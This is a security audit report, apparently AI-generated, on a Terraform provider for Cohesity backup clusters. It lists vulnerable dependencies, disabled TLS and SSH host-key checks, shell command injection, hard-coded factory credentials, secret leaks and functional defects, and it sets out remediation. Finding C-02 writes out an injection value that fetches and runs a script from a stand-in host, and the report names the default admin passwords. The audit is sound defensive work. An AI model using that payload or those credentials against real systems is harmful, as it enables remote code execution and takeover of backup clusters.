---
report: 002
date: 2026-12-15 12:32
branch: feature/plugin-framework-migration
parent: n/a (full-repository scan, scope=files)
stacks: [Go, Terraform HCL, Bash (embedded), JSON]
files_reviewed: 30 Go files (6 694 LOC) + examples/, docs/, CI/build files
issues: { critical: 3, high: 10, medium: 19, low: 9 }
reviewer: sdlc-review-code (R.A.I.L.G.U.A.R.D. security framework, local-only)
---

# Report 2 — Security Scan

## 1. Overview

| Item | Value |
|------|-------|
| Repository | `terraform-provider-cohesity` |
| Branch / commit | `feature/plugin-framework-migration` @ `35de02c` (+ uncommitted gofmt-only changes) |
| Scope | Entire repository — every Go source file, embedded shell script, examples, docs, CI and build config, `go.mod`/`go.sum`, git history (secret search) |
| AI skill | **`sdlc-review-code`** — R.A.I.L.G.U.A.R.D. security reasoning framework, Golden Rules GR-001…GR-015, Go secure-coding patterns, CVE triage procedure. Skill guardrails: *local operations only, code never transmitted to external services*. |
| Deterministic scanners (local) | `govulncheck` v1.1.4 (call-graph reachability, **offline DB** `file:///…/vulndb`), `osv-scanner` v2.5.1 (`--offline-vulnerabilities`, local OSV DB), `gosec` (SAST), `staticcheck`, `go vet`, git-history secret grep |
| Data-egress statement | No repository source code or repository data was sent anywhere. The only network traffic was: downloading the public Go vulnerability DB (`vuln.go.dev/vulndb.zip`) and OSV Go DB **once**, and downloading the scanner binaries / public Go modules from `proxy.golang.org`. All analysis ran on the local machine. |

### Result at a glance

| Category | Critical | High | Medium | Low | Total |
|----------|---------:|-----:|-------:|----:|------:|
| Code / configuration security findings (section 4) | 3 | 7 | 12 | 8 | 30 |
| Functional defects with safety impact (section 5) | 0 | 3 | 7 | 1 | 11 |
| **Total** | **3** | **10** | **19** | **9** | **41** |
| Dependency advisories, `osv-scanner` (section 3) | 9 | 6 | 11 | 2 (+31 unscored) | 59 |
| Dependency advisories **reachable from provider code**, `govulncheck` | — | — | — | — | **73** (60 Go stdlib, 10 x/net, 8 x/crypto, 4 grpc, 1 x/text; IDs overlap between stdlib and x/net) |

**Bottom line.** The three Critical issues are (1) TLS certificate verification is disabled for *all* traffic to the Cohesity cluster with no way to turn it on, (2) shell command injection in every SSH/`iris_cli` code path, and (3) hard-coded factory credentials (`admin/admin`, `Cohe$1ty`) that the NGCE cluster resource uses and never rotates. All dependency CVEs are fixed by the upgrade validated in Report 1 (post-upgrade `govulncheck`: *No vulnerabilities found*).

---

## 2. Security architecture assessment (R.A.I.L.G.U.A.R.D.)

| Pillar | Assessment |
|--------|------------|
| **R — Risk first** | The provider holds the highest-value secrets in a backup estate: cluster admin credentials, Linux `support` password (sudo is enabled by the provider itself), vCenter / NetApp / SMB / SMTP / SNMP credentials and a GCP service-account private key. Blast radius of compromise = the entire Cohesity cluster and every protected source. Any unauthenticated network position between the Terraform runner and the cluster is enough to harvest them (C-01, H-01). |
| **A — Attached constraints (red lines)** | Violated: **AC-01** hard-coded secrets (C-03), **AC-04** disabled TLS verification (C-01), **AC-05** secrets in output (H-02, H-03), **AC-06** shell with user-controlled input (C-02), **AC-07** MD5/DES (M-04). Not applicable: AC-02, AC-03 (no SQL), AC-08 (no CORS), AC-10 (auth enforced by cluster). |
| **I — Interpretive framing** | Input trust boundary: values in Terraform configuration, `tfvars`, module inputs and provider env vars are *partially trusted* — in CI/CD they often originate from pull requests, ticket systems or shared variable sets. They must never reach a shell unescaped. Server responses from the cluster are *untrusted* until TLS identity is verified. |
| **L — Local defaults** | Insecure defaults throughout: `InsecureSkipVerify: true`, `ssh.InsecureIgnoreHostKey()`, `http.Client{Timeout: 0}`, SNMP `V2C` + MD5/DES, SMTP `use_ssl=false`, example security groups open to `0.0.0.0/0`. |
| **G — Generative path checks** | (1) Input → `fmt.Sprintf` → `ssh.Session.Run/Start` (C-02). (2) Secrets → request body → `fmt.Errorf(... body ...)` → Terraform diagnostics (H-02). (3) Secrets → `--password=` argv on remote host (H-03). (4) GCP key → `/tmp` on cluster (H-04). (5) No `context.Context` propagated to any network call (M-07). |
| **U — Uncertainty disclosure** | (a) Whether NGCE nodes accept REST cluster-create before a cluster exists must be confirmed on the NGCE image (affects the recommended fix for C-02/C-03). (b) Whether `PUT /v2/syslog/{id}` without `isTlsEnabled` resets TLS (M-10) needs API confirmation. (c) gRPC CVEs are server-side; the provider's gRPC server only listens for the local Terraform process (go-plugin, mTLS), so practical exploitability is low even though `govulncheck` marks them reachable. |
| **A — Auditability** | No `SECURITY:` markers, no `nosec` suppressions (gosec: `nosec: 0`), no security tests except `provider_sensitive_test.go` (good: enforces `Sensitive` on credential-looking attribute names). Logging is unstructured `log.Printf`, so there is no masking. |
| **R+D — Revision triggers** | Framework migration (Report 3) is the natural point to fix the schema-level items (write-only secrets, validators, timeouts) and the client consolidation (Report 1) fixes transport-level items. |

---

## 3. Dependency vulnerabilities

### 3.1 `osv-scanner` (offline) — by module and severity (CVSS)

| Module (version) | Critical ≥9.0 | High 7.0–8.9 | Medium 4.0–6.9 | Low <4.0 | Unscored | Total | Fixed in |
|------------------|---:|---:|---:|---:|---:|---:|----------|
| `golang.org/x/crypto` v0.23.0 | 8 | 3 | 6 | 0 | 5 | 22 | v0.61.0 covers all |
| `golang.org/x/net` v0.23.0 | 0 | 0 | 3 | 0 | 19 | 22 | v0.64.0+ |
| `google.golang.org/grpc` v1.63.2 | 1 | 3 | 1 | 0 | 0 | 5 | v1.83.2+ (latest v1.86.0) |
| `go.mongodb.org/mongo-driver` v1.14.0 | 0 | 0 | 1 | 0 | 0 | 1 | v1.17.7 |
| `github.com/cloudflare/circl` v1.3.7 | 0 | 0 | 0 | 2 | 0 | 2 | v1.6.3 |
| `golang.org/x/text` v0.15.0 | 0 | 0 | 0 | 0 | 2 | 2 | v0.41.0 |
| `golang.org/x/mod` v0.17.0 | 0 | 0 | 0 | 0 | 2 | 2 | v0.40.0 |
| `golang.org/x/sys` v0.20.0 | 0 | 0 | 0 | 0 | 1 | 1 | v0.44.0 |
| `github.com/yuin/goldmark` v1.7.1 | 0 | 0 | 0 | 0 | 1 | 1 | v1.7.17 |
| `go.opentelemetry.io/otel` v1.24.0 | 0 | 0 | 0 | 0 | 1 | 1 | v1.47.0 |
| **Total** | **9** | **6** | **11** | **2** | **31** | **59** | |

Most severe individual advisories:

| ID | CVSS | Module | Summary | Reachable from provider code? |
|----|-----:|--------|---------|------------------------------|
| CVE-2026-46595 / GO-2026-5023 | 10.0 | x/crypto/ssh | `VerifiedPublicKeyCallback` permissions skip enforcement | No (server-side API) |
| CVE-2024-45337 / GO-2024-3321 | 9.1 | x/crypto/ssh | Misuse of `ServerConfig.PublicKeyCallback` → authorization bypass | No (server-side) |
| CVE-2026-39830 / GO-2026-5017 | 9.1 | x/crypto/ssh | Client can cause server deadlock on unexpected responses | **Yes** — `services.ExecuteSSHCommand` |
| CVE-2026-39831 / GO-2026-5019 | 9.1 | x/crypto/ssh | Bypass of FIDO/U2F physical interaction | **Yes** (flagged by call graph) |
| CVE-2026-39834 / GO-2026-5020 | 9.1 | x/crypto/ssh | Infinite loop on large channel writes | **Yes** — `services.TransferFile`/`ExecuteSSHCommand` |
| CVE-2026-33186 / GO-2026-4762 | 9.1 | grpc | Authorization bypass via missing leading slash in `:path` | **Yes** (plugin gRPC server; local-only listener — low practical risk) |
| CVE-2026-46597 / GO-2026-5013 | 7.5 | x/crypto/ssh | Byte arithmetic underflow → **client panic** | **Yes** — a malicious/MITM SSH server (see H-01) can crash the provider |
| CVE-2026-39829 / GO-2026-5018 | 7.5 | x/crypto/ssh | Pathological RSA/DSA parameters → DoS | **Yes** |

### 3.2 `govulncheck` (offline, call-graph reachability)

> *"Your code is affected by 73 vulnerabilities from 3 modules and the Go standard library. This scan also found 28 vulnerabilities in packages you import and 30 vulnerabilities in modules you require, but your code doesn't appear to call these vulnerabilities."*

| Source | Reachable IDs | Notable examples (call path from provider code) |
|--------|--------------:|------------------------------------------------|
| Go standard library `go1.22` | 60 | GO-2025-3420 / GO-2024-2600 sensitive headers (incl. `Authorization: Bearer …`) forwarded on cross-domain redirect — `services.GetAccessToken → http.Client.Post`; GO-2024-2687 HTTP/2 CONTINUATION flood; GO-2025-3563 request smuggling; multiple `crypto/x509` / `crypto/tls` verification bugs (moot while verification is disabled — C-01) |
| `golang.org/x/net` | 10 | HTTP/2 transport infinite loop (GO-2026-4918), IDNA CPU exhaustion (GO-2026-7051) via `UpdateGcpProtectionSource → http.Client.Do` |
| `golang.org/x/crypto` | 8 | SSH client DoS/panic paths via `ExecuteSSHCommand`, `NewSSHClient` |
| `google.golang.org/grpc` | 4 | via `main → plugin.Serve` |
| `golang.org/x/text` | 1 | infinite loop on invalid input |

**Remediation (validated):** Go `1.26.0`/toolchain `1.27.5` + `go get -u` + `x/crypto v0.61.0` + `goldmark v1.7.17` ⇒ `govulncheck`: **No vulnerabilities found**; `osv-scanner`: **0**. See Report 1 §1.

---

## 4. Code and configuration findings

### Critical issues (must fix)

#### [Critical] C-01 — TLS certificate verification disabled for all Cohesity API traffic, not configurable
**File**: `cohesity/services/http_client_v1.go:111-118` (used by every raw call and, via `GetClientV2`, by the go-sdk transport at `cohesity/services/http_client_v2.go:35`); `management-sdk-go/managementsdk/CohesityManagementSdk.go:113,128` (`SetSkipSSL(true)` hard-coded)
**Function**: `initHttpClientInstance`, `GetClientV2`, `CohesityManagementSdk.NewCohesitySdkClient`
**Category**: Security — Transport (CWE-295, AC-04, GR-004)

```go
return &http.Client{
    Timeout: 0,
    Transport: &http.Transport{
        TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
    },
}
```

**Description**: Every HTTPS connection to the cluster accepts any certificate. There is no provider option to supply a CA or enable verification.
**Impact**: A network-positioned attacker (shared VLAN, compromised router, DNS spoofing of `cluster_vip`) can transparently MITM and harvest: cluster admin username/password (sent in the `/accessTokens` body on *every* CRUD call), bearer tokens, vCenter / NetApp / SMB / SMTP / SNMP credentials and the GCP service-account private key. It also allows tampering with backup policies (e.g., shortening retention or disabling DataLock).
**Recommendation**: Build one `http.Client` in provider `Configure` (`go-cleanhttp` transport, `MinVersion: tls.VersionTLS12`, verification **on**), add provider attributes `ca_certificate` (PEM) / `ca_certificate_file` and an explicit opt-out `insecure_skip_verify` (default `false`, warning diagnostic when `true`). Remove `management-sdk-go` (its transport cannot be fixed). Pass the client to go-sdk via `httptransport.NewWithClient`.

#### [Critical] C-02 — OS command injection in SSH / `iris_cli` command construction
**Files / lines**:
- `cohesity/resource_cohesity_ngce_cluster_helper.go:143-157` — cluster-create command: `name`, `hostname`, `ntp_servers`, `domain_names`, `apps_subnet*` are interpolated inside `'…'` with **no escaping** (`name`, `hostname`, `ntp_servers` have no validation at all).
- `cohesity/resource_cohesity_ngce_cluster_helper.go:216-218, 248-250, 281-283, 382-383` — `--username=%s --password=%s` (username unescaped; password passed through `utils.EscapeSpecialSymbols`, a *regex* escaper that does not escape `;`, `&`, `` ` ``, `'`, `"`, `<`, `>`, whitespace or newlines).
- `cohesity/resource_cohesity_gcp_external_target.go:77` — `bucket_name`, `project_id`, `client_email`, `tier_type`, username and password interpolated unescaped into `iris_cli vault create …`.

**Function**: `execCreateClusterCmd`, `execRemoveNodeCmd`, `execAddNodesCmd`, `fetchClusterStatus`, `resourceCohesityGCPExternalTargetCreate`
**Category**: Security — Injection (CWE-78, AC-06)

```go
cmd := fmt.Sprintf("%s '%s' '%s' '%s' ...", CreateClusterScriptLocation, clusterParams.Name, ...)
...
cmd := fmt.Sprintf("/home/support/bin/iris_cli ... --username=%s --password=%s ... vault create ... bucket-name=%s goog-project-id=%s ...",
    clusterUsername, clusterPassword, bucketName, projectId, clientEmail, tierType)
```

**Impact**: A value such as `name = "x'; curl -s http://evil/p | sh; echo '"` or a cluster password containing `;` executes arbitrary commands on the cluster node as `cohesity` or `support` — and the provider itself enables **sudo** for `support` (`EnableSudoAccess`). Anyone who can influence Terraform inputs (CI variables, module inputs, PR-driven `tfvars`) gains root on the backup cluster.
**Recommendation**: Preferred — eliminate SSH: go-sdk `clusters.CreateCloudCluster` / `ExpandCloudCluster` / `MarkNodeForRemoval`, `nodes.RemoveNode`, v2 `external_target.CreateExternalTarget` (Report 1 §6.3). Interim — strict allow-list validators on every interpolated attribute (`^[A-Za-z0-9._-]{1,64}$` for names/buckets, `net.ParseIP`/FQDN regex for hosts, email regex), POSIX single-quote escaping (`'` → `'\''`) for every argument, and pass passwords through stdin / environment rather than argv. Delete `utils.EscapeSpecialSymbols` usage for shell purposes.

#### [Critical] C-03 — Hard-coded factory credentials used and left active on created clusters
**Files / lines**: `cohesity/resource_cohesity_ngce_cluster_helper.go:18` (`DefaultCohesityPswd = "Cohe$1ty"` for SSH as `cohesity`), `:79-80` (`ClusterUsername: "admin", ClusterPassword: "admin"`), embedded script `:472, :499, :503` (`--username=admin --password=admin`); `examples/cohesity_cloud_cluster/aws/cluster_create/main.tf:155, 184` (`--password=admin`, `sshpass -p 'Cohe$1ty'`).
**Function**: `execCreateClusterCmd`, `enableSupportUser`, `getClusterCreateScriptContent`
**Category**: Security — Credentials (CWE-798, CWE-1392, AC-01, GR-001)
**Description**: The NGCE resource authenticates with publicly known factory defaults and **never rotates the `admin` password** after creating the cluster.
**Impact**: Every cluster created by `cohesity_ngce_cluster` is left reachable with `admin/admin` on its management VIP until someone changes it manually — full administrative takeover of the backup platform by anyone who can reach the VIP.
**Recommendation**: Add a required, sensitive (write-only in the Framework) `admin_password` attribute; change the admin password as the final step of Create (v1 `principals.UpdateUser` / reset API) and fail the apply if rotation fails; take the bootstrap password as input instead of a constant; remove literal passwords from examples (use `var.*` with `sensitive = true`).

### High priority issues (should fix)

#### [High] H-01 — SSH host-key verification disabled with password authentication
**File**: `cohesity/services/ssh_client.go:22` — `HostKeyCallback: ssh.InsecureIgnoreHostKey()`
**Category**: Security — Transport (CWE-322; gosec G106)
**Impact**: MITM on port 22 captures the `support`/`cohesity` passwords in clear and can return forged `iris_cli` output (e.g., fake "cluster created" JSON). Combined with reachable x/crypto client-panic CVEs (§3.1) a malicious server can also crash the provider.
**Recommendation**: Remove SSH (preferred). Otherwise accept an `ssh_host_key`/`known_hosts` attribute and use `knownhosts.New(...)`; fail closed.

#### [High] H-02 — Secrets embedded in Terraform error diagnostics
**Files / lines**:
- `cohesity/services/gcpsource_helper.go:209` and `:402` — error text includes `string(requestBodyJSON)`, which contains the GCP service-account **private key** (as an ASCII int array) and client email.
- `cohesity/services/netappsource_helper.go:135` — error includes the marshalled body with NetApp and SMB **passwords**.

**Category**: Security — Information disclosure (CWE-209/532, AC-05, AC-09, GR-006)
**Impact**: Any API error prints the secret to the terminal, CI job logs, Terraform Cloud/Enterprise run logs and log aggregators. `Sensitive: true` on the attribute does not protect error strings.
**Recommendation**: Never include request bodies in errors; return status code + server error message only. Add a unit test that asserts error strings do not contain secret inputs.

#### [High] H-03 — Cluster passwords exposed in remote process arguments and logs
**Files / lines**: `resource_cohesity_ngce_cluster_helper.go:216, 248, 281, 382` and `resource_cohesity_gcp_external_target.go:77` (`--password=<cluster password>` in argv); `services/ssh_client.go:64, 74` log every STDOUT/STDERR line at INFO; `resource_cohesity_gcp_external_target.go:82` logs full command output.
**Category**: Security — Information disclosure (CWE-214, CWE-532)
**Impact**: Any local user / process-accounting / auditd on the cluster node can read the cluster admin password from `/proc/<pid>/cmdline` for the 30 s+ each command runs; `TF_LOG=INFO` output captures CLI output.
**Recommendation**: REST APIs (preferred) or `--password` via stdin; drop per-line INFO logging of remote output (DEBUG with redaction via `tflog.MaskFieldValuesWithFieldKeys`).

#### [High] H-04 — GCP service-account private key left on the cluster in `/tmp`
**Files / lines**: `cohesity/resource_cohesity_gcp_external_target.go:72` → `services.TransferFile(client, privateKeyFilePath, "/tmp/gcp_bucket_config")`; `services/ssh_client.go:88-115` (`cat > destination`, default umask).
**Category**: Security — Sensitive data at rest (CWE-312, CWE-377, CWE-459)
**Impact**: The key persists after the vault is created (never deleted; predictable path; typically mode 0644 → readable by every local account on the node). Delete of the resource is a no-op, so it is never cleaned up.
**Recommendation**: Use v2 `external_target.CreateExternalTarget` (key sent in request body over verified TLS). Interim: `umask 077; mktemp`, delete in the same session (`trap 'rm -f "$f"' EXIT`).

#### [High] H-05 — Reachable vulnerable dependencies and EOL Go toolchain
**Files**: `go.mod` (`go 1.22.0`, `golang.org/x/crypto v0.23.0`, `terraform-plugin-sdk/v2 v2.34.0` → `grpc v1.63.2`, `x/net v0.23.0`)
**Category**: Security — Supply chain (GR-013; §3)
**Impact**: 73 reachable advisories incl. SSH client panic/infinite loop, Authorization header leakage on redirect, HTTP/2 DoS.
**Recommendation**: Apply the validated upgrade (Report 1 §5.1). Add `govulncheck` to CI.

#### [High] H-06 — Insecure example infrastructure (copied by users)
**Files**: `examples/cohesity_cloud_cluster/aws/cluster_create/rules.json` (47 rules) and `examples/cohesity_cloud_cluster/aws/security_group_create/rules.json` (49 rules) — every **ingress** rule uses `"cidr_blocks": ["0.0.0.0/0"]`, including SSH (22), SNMP, metadata services, key management, Iris proxy, cluster healing; `examples/cohesity_cloud_cluster/aws/cluster_create/main.tf:184` uses `sshpass -p 'Cohe$1ty' ssh -o StrictHostKeyChecking=no`.
**Category**: Security — Misconfiguration (CWE-284)
**Impact**: Following the example exposes the entire cluster management/data plane to the Internet with factory credentials.
**Recommendation**: Default ingress CIDR to a required `var.allowed_cidrs` (no default), keep only the ports needed, add a prominent warning; remove `sshpass`/`StrictHostKeyChecking=no`.

#### [High] H-07 — Provider process termination (`log.Fatalf`) → crash and possible orphaned infrastructure
**Files / lines**: `cohesity/utils/utils.go:72` (inside a `DiffSuppressFunc`, i.e. during *plan*), `cohesity/resource_cohesity_ngce_cluster.go:360`, `cohesity/resource_cohesity_ngce_cluster_helper.go:175, 192`.
**Category**: Safety / Availability (CWE-617)
**Impact**: `log.Fatalf` calls `os.Exit(1)` inside the plugin; Terraform reports *"plugin crashed"*. If it happens after the cluster was created (`extractJSONFromCreateClusterCmdOutput`, line 175) the resource ID is never written to state → the cluster is orphaned and a re-apply attempts creation again on the same nodes.
**Recommendation**: Return errors/diagnostics everywhere; never call `log.Fatal*`/`panic` in provider code; add `-race` unit tests for the parsers.

### Medium priority issues (consider fixing)

| ID | Title | File:line | Category | Why it matters | Recommendation |
|----|-------|-----------|----------|----------------|----------------|
| M-01 | All resource secrets persisted in state in clear text | `source_vmware.password`, `source_netapp.password/smb_password`, `source_gcp.client_private_key`, `configure_smtp.password` (`resource_cohesity_configure_smtp.go:74,113` writes it back), `configure_snmp.*_password` (Read copies from API, `snmpconfigure_helper.go:24-38`) | Secret storage (CWE-312) | `Sensitive` only hides CLI output; anyone with state read access gets all credentials | Framework **write-only** attributes (`WriteOnly: true`, TF ≥ 1.11) with `*_wo_version` triggers; recommend encrypted remote state |
| M-02 | Webhook URL and `curl_options` not `Sensitive` and logged at INFO | `resource_cohesity_configure_notification_rules.go:69-79, 164, 178` | Info disclosure (CWE-532) | Slack/Teams webhook URLs and `-H "Authorization: …"` curl options are credentials | Mark `Sensitive`; remove `%+v` logging of the rule |
| M-03 | JSON request built with `fmt.Sprintf` containing a password | `services/http_client_v1.go:67` | Injection (CWE-116) | Password with `"` or `\` corrupts JSON or injects fields (`linuxUsername`) | `json.Marshal` a struct, or go-sdk `principals.UpdateLinuxCredentials` |
| M-04 | Weak SNMP cryptography defaults/options | `services/snmpconfigure_helper.go:52-56` (V2C users forced to `kAuthMD5`/`kPrivDES`), `:63-81` (V3 allows MD5/DES); `resource_cohesity_configure_snmp.go:58` default `V2C` | Crypto (AC-07, CWE-327) | MD5/DES are broken; V2C community strings are cleartext | Default V3 + SHA/AES; validators `OneOf("SHA","AES")`; deprecate MD5/DES with warnings |
| M-05 | Data race and truncated output in `ExecuteSSHCommand` | `services/ssh_client.go:57-84` | Concurrency (CWE-362) | Two goroutines write one `bytes.Buffer`; function returns before scanners drain → partial JSON → wrong branch in node add/remove logic | Use `session.CombinedOutput` or `sync.WaitGroup` + mutex; run tests with `-race` |
| M-06 | World-writable script executed on node, never removed | `services/ssh_client.go:127` (`chmod 777`), `resource_cohesity_ngce_cluster_helper.go:19,136` | Permissions (CWE-732) | Any local account can modify `/home/cohesity/cluster_creation.sh` before execution | `0700`, remove after run — or REST (C-02) |
| M-07 | No timeouts and `context.Context` ignored on all network / SSH / sleep paths | `services/http_client_v1.go:113` (`Timeout: 0`), every helper uses `http.NewRequest` (no ctx); `time.Sleep` loops: `resource_cohesity_job_run.go:106,124,146`, `ngce_cluster_helper.go:74,328`, embedded script up to 100×30 s | Availability (GR-012, CWE-400) | Hung cluster = hung `terraform apply` forever; Ctrl-C / TFC cancel ignored | Shared client with timeouts; `http.NewRequestWithContext(ctx…)` / go-sdk `WithContext(ctx)`; `select { case <-ctx.Done(): … case <-time.After(…) }`; Framework `timeouts` blocks |
| M-08 | Errors silently discarded | 73 unhandled errors (gosec G104, mostly `d.Set`), SA4006 at `resource_cohesity_job_vmware.go:176, 366`, `resource_cohesity_source_vmware.go:193` | Error handling (GR-008) | State drift is never detected; discarded errors lead to nil dereferences (DEF-03) | Check every error; the Framework surfaces `resp.State.Set` diagnostics automatically |
| M-09 | Arbitrary local file read via `client_private_key_file_path` | `services/ssh_client.go:95` (gosec G304) | File handling | Any readable local file is shipped to the cluster | Accept key *contents* (write-only attribute) instead of a path; or validate path and file mode |
| M-10 | Syslog TLS may be dropped on update; `is_tls_enabled` not in schema | `services/syslog_server_helper.go:29-34` (TLS only set on create), `resource_cohesity_syslog_server.go:109` | Config integrity | Update could revert to cleartext syslog (needs API confirmation) | Always send `IsTLSEnabled` (attribute `tls_enabled`, default `true`) |
| M-11 | `.gitignore` does not exclude Terraform artefacts | `.gitignore` (only `.vscode*`, `.DS_Store`); untracked `examples/vmware-workflow/.terraform/` already present | Secret hygiene | State files and `*.tfvars` with secrets can be committed accidentally | Add `.terraform/`, `*.tfstate*`, `*.tfvars` (except `example_*.tfvars`), `crash.log`, `.terraformrc` |
| M-12 | No security gates in CI | `.travis.yml` dead (Go 1.12.6); only `release.yml` | Governance | Regressions and new CVEs ship unnoticed | PR workflow: `go vet`, `golangci-lint` (incl. `gosec`), `govulncheck`, `-race` unit tests |

### Low priority issues (optional)

| ID | Title | File:line | Recommendation |
|----|-------|-----------|----------------|
| L-01 | Unchecked integer narrowing (gosec G115 ×14): `int → int32` for ports, versions, durations; ports have no range validation in SMTP/SNMP | `services/smtpconfigure_helper.go:16`, `services/snmpconfigure_helper.go:114-115`, `services/backup_policy_helper.go` (many), `utils/utils.go:121-125` | Validators `int64validator.Between(1, 65535)`; checked conversion helpers |
| L-02 | Writing to plugin stdout with `fmt.Print*` | `services/http_client_v1.go:41, 49, 56, 104-106`; `resource_cohesity_ngce_cluster_helper.go:74` | Use `tflog`; never print response bodies (GR-007) |
| L-03 | Literal placeholder passwords in docs and examples | `docs/index.md:19-21`, `docs/resources/configure_smtp.md:21`, `configure_snmp.md:24-34`, `source_vmware.md:19`, `examples/vmware-workflow/main.tf:2-12` | Use `var.*` with `sensitive = true` / env vars in all examples |
| L-04 | Access-token response status not checked; a token minted per CRUD call | `services/http_client_v1.go:39-61` | Check `StatusCode`; cache one token per provider instance; refresh on 401 |
| L-05 | Raw API response bodies returned in errors | `notification_config_helper.go:235, 265, 276`, `syslog_server_helper.go:43, 60, 77`, `gcpsource_helper.go:268, 326` | Return parsed error message only |
| L-06 | Internal hostnames / IP ranges committed | `cohesity/acceptance_test_variables.go:16-60` (`vc-67.eco.eng.cohesity.com`, `10.2.x.x`, `10.9.33.x`) | Read from env vars (`TF_ACC_*`) |
| L-07 | `github.com/cohesity/go-sdk` has no LICENSE file | upstream repo | Ask owners to add a license (compliance) |
| L-08 | Dead code / deprecated APIs | 28 unused vars (U1000), `GetAccessTokenV2` unused, commented-out code blocks, `resource.TestCase.Providers` deprecated (SA1019 ×3) | Delete; migrate tests to `terraform-plugin-testing` (GR-010) |

---

## 5. Functional defects with safety impact

These are not vulnerabilities in the classic sense, but in a data-protection product they can cause silent data-loss scenarios, crashes or undetected drift.

| ID | Severity | Defect | File:line | Proposed fix |
|----|----------|--------|-----------|--------------|
| DEF-01 | **High** | `cohesity_job_run` reports **success when `operation_timeout` expires** without the run finishing (loop exits and returns the job ID with no diagnostics). Automation that deletes source data after a "successful" backup can lose data. | `resource_cohesity_job_run.go:112-126` | Return an error on timeout; check `ctx.Done()`. |
| DEF-02 | **High** | `backup_smb_volumes = true` always panics: `WithSMBCredentials` writes through a nil `SmbCredentials` pointer. | `services/netappsource_helper.go:37-40` | Allocate `&modelsV2.SmbMountCredentials{}` first. |
| DEF-03 | **High** | Nil-pointer / index-out-of-range panics: ignored `NewCohesityClientV2` error then `clientV2.GetProtectionPolicy` (`job_vmware.go:176-180`); ignored `GetProtectionJobs` error then `result[0]` (`job_vmware.go:366-382`); `protectionJob[0]` and `result[0]` without length checks (`job_run.go:80, 116, 142`); ignored list error then deref (`source_vmware.go:193-198`); unconditional pointer derefs in log lines (`backup_policy.go:518, 672`) panic when `backup_policy`/`incremental` are omitted; `FilterIPConfig`/`SmbCredentials` derefs (`source_netapp.go:132-138`); `sourceInfo.Entity` on nil (`source_gcp.go:73`); `clusterInfo.NetworkConfig.ManualNetworkConfig.*` (`ngce_cluster.go:301-307`). | various | Check every error and length; guard pointers (Framework migration forces this). |
| DEF-04 | Medium | `cohesity_backup_policy`: `full_backups` never sent (reads `entry["full_backups"]` instead of `schedule`/`retention`); Read writes full-backup objects into `backup_policy.run_timeouts` using raw SDK models; flatten helpers store `*string` in maps so `d.Set` fails silently; no importer. | `services/backup_policy_helper.go:193-194, 591, 686, 716, 746, 770`; `resource_cohesity_backup_policy.go:581-593` | Fix keys and dereference; add importer and unit tests for expand/flatten round-trip. |
| DEF-05 | Medium | `cohesity_configure_notification_rules`: `alert_types` is never sent (code checks non-existent `alert_names`); Read sets `alert_names` (not in schema) and struct slices (fail silently); Update does not refresh state. | `services/notification_config_helper.go:195-197`; `resource_cohesity_configure_notification_rules.go:207-209, 233-238` | Use `alert_types`; flatten targets to `[]map[string]interface{}`; call Read after Update. |
| DEF-06 | Medium | `cohesity_source_vmware`: Update checks `HasChange("vmwareType")` (wrong key) so `vmware_type` changes are silently ignored; Read only checks existence, never refreshes attributes. | `resource_cohesity_source_vmware.go:244, 180-207` | `vmware_type` + `RequiresReplace`; populate state from API. |
| DEF-07 | Medium | `cohesity_source_netapp`: password / SMB password rotations are ignored (`HasChanges` list omits them). | `resource_cohesity_source_netapp.go:142` | Include `password`, `smb_password`. |
| DEF-08 | Medium | `cohesity_gcp_external_target`: Read/Update/Delete are no-ops — changes silently ignored, drift invisible, destroy leaves the vault (and the key file, H-04). | `resource_cohesity_gcp_external_target.go:86-94` | Implement via `external_target` API; mark immutable attributes `RequiresReplace`. |
| DEF-09 | Medium | `cohesity_ngce_cluster`: Read opens an SSH session on every refresh and never closes it (leak), each refresh sleeps ≥ 30 s (`cluster status && sleep 30`); Delete only forgets state (undocumented). | `resource_cohesity_ngce_cluster.go:264, 460-466`; helper `:382-383` | REST `GetCluster`/`GetClusterStatus`; `defer client.Close()`; document destroy semantics. |
| DEF-10 | Medium | `cohesity_syslog_server`: GET expects HTTP 202; `BuildSyslogServerParam` returns `nil` on bad `program_names` and the nil body is sent as `null`; ID parse errors ignored. | `services/syslog_server_helper.go:24-34, 42` | go-sdk `syslog.*` typed calls; return errors. |
| DEF-11 | Low | `Default` on list *element* schemas (`severities`, `categories`) has no effect in SDKv2 — the documented defaults are never applied. | `resource_cohesity_configure_notification_rules.go:98, 107` | Remove, or implement explicitly (behaviour change — see Report 3). |

---

## 6. Fix plan (advisory, not implemented)

| Order | Items | Change | Files | Risk / side effects |
|------:|-------|--------|-------|---------------------|
| 1 | H-05, all §3 | Go 1.26 + dependency upgrade; fix 32 `log.Printf(err.Error())` | `go.mod`, `go.sum`, 5 resource files + 3 tests | Low — validated in scratch copy |
| 2 | C-01, L-04, M-07 | Single shared go-sdk client built in `Configure`; verified TLS + CA attrs; timeouts; context propagation; token cache | `provider.go`, `services/http_client_*.go`, all resources | Users with self-signed certs need `ca_certificate` or `insecure_skip_verify = true`; ships in the single v3.0.0 migration release (Report 3 BC-05) |
| 3 | C-02, C-03, H-01, H-03, H-04, M-05, M-06, M-09, DEF-08, DEF-09 | Replace SSH/`iris_cli` with REST; rotate admin password on create; remove factory constants | `resource_cohesity_ngce_cluster*.go`, `resource_cohesity_gcp_external_target.go`, `services/ssh_client.go` (delete) | Must validate REST cluster-create on NGCE images; until then apply interim escaping + validators |
| 4 | H-02, M-02, L-02, L-05 | Error/log redaction; `tflog` with masking | `services/*.go`, notification resource | Low |
| 5 | H-07, DEF-01…DEF-07, DEF-10, M-08 | Remove `log.Fatalf`; error/length checks; fix mapping bugs; add unit tests (expand/flatten, parsers, `-race`) | listed files | Behaviour fixes may surface drift on next plan (intended) |
| 6 | M-01, M-04, M-10, L-01 | Write-only secrets, SNMP crypto defaults, syslog TLS, validators — implement during Framework migration | resources | Delivered in the v3.0.0 migration release; write-only secrets added alongside existing attributes (originals deprecated) — Report 3 §7.1 |
| 7 | H-06, L-03, L-06, M-11, M-12 | Examples/docs hardening, `.gitignore`, CI security workflow | `examples/`, `docs/`, `.github/workflows/`, `.gitignore` | None |

---

## 7. Checklist status

- [ ] No sensitive data logged — **fails** (H-02, H-03, M-02)
- [x] Parameterized queries used — n/a (no database)
- [ ] Tests included for impacted areas — **fails** (only provider schema tests; no unit tests for services/utils)
- [ ] Security red-line constraints checked (no violations) — **fails** (AC-01, AC-04, AC-05, AC-06, AC-07)
- [ ] Language-specific secure patterns verified (Go: context, timeouts, TLS, error wrapping, goroutine safety) — **fails** (M-05, M-07, C-01)
